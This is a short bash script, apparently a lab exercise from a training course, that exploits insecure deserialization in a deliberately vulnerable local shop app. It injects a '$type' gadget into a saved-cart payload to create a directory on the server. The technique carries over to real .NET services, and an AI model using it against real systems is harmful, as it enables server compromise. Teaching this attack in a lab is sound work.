#!/usr/bin/env bash
# Chapter 9: build a "saved cart" that carries a gadget, and send it to the vulnerable restore endpoint.
# Usage: TOKEN=<alice's access token> ./gadget-cart.sh [directory-to-create]
set -euo pipefail

HOST=${HOST:-http://localhost:5075}
TARGET=${1:-/tmp/vulnshop-was-here}

PAYLOAD=$(cat <<JSON
{"Lines":[{"\$type":"VulnShop.Features.Cart.ProductLine, VulnShop","ProductId":3,"Quantity":1}],
 "Metadata":{"note":{"\$type":"VulnShop.Features.Admin.ExportOptions, VulnShop","Directory":"$TARGET"}}}
JSON
)
CART=$(printf '%s' "$PAYLOAD" | base64 -w0 | tr '+/' '-_' | tr -d '=')

curl -s -X POST "$HOST/vulnerable/ch09/cart/restore" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"cart\":\"$CART\"}"
echo
ls -ld "$TARGET"
